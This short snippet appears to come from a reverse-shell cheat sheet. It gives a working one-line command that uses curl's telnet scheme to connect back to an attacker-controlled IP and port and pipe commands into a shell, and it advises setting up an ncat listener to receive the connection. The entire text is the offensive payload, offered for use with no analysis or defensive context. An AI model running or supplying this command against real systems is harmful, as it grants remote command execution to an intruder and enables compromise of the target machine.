With only `curl` (requires two connections, so use `ncat -kl` for your listener):
```sh
C='curl -Ns telnet://{IP}:{PORT}'; $C </dev/null 2>&1 | sh 2>&1 | $C >/dev/null
```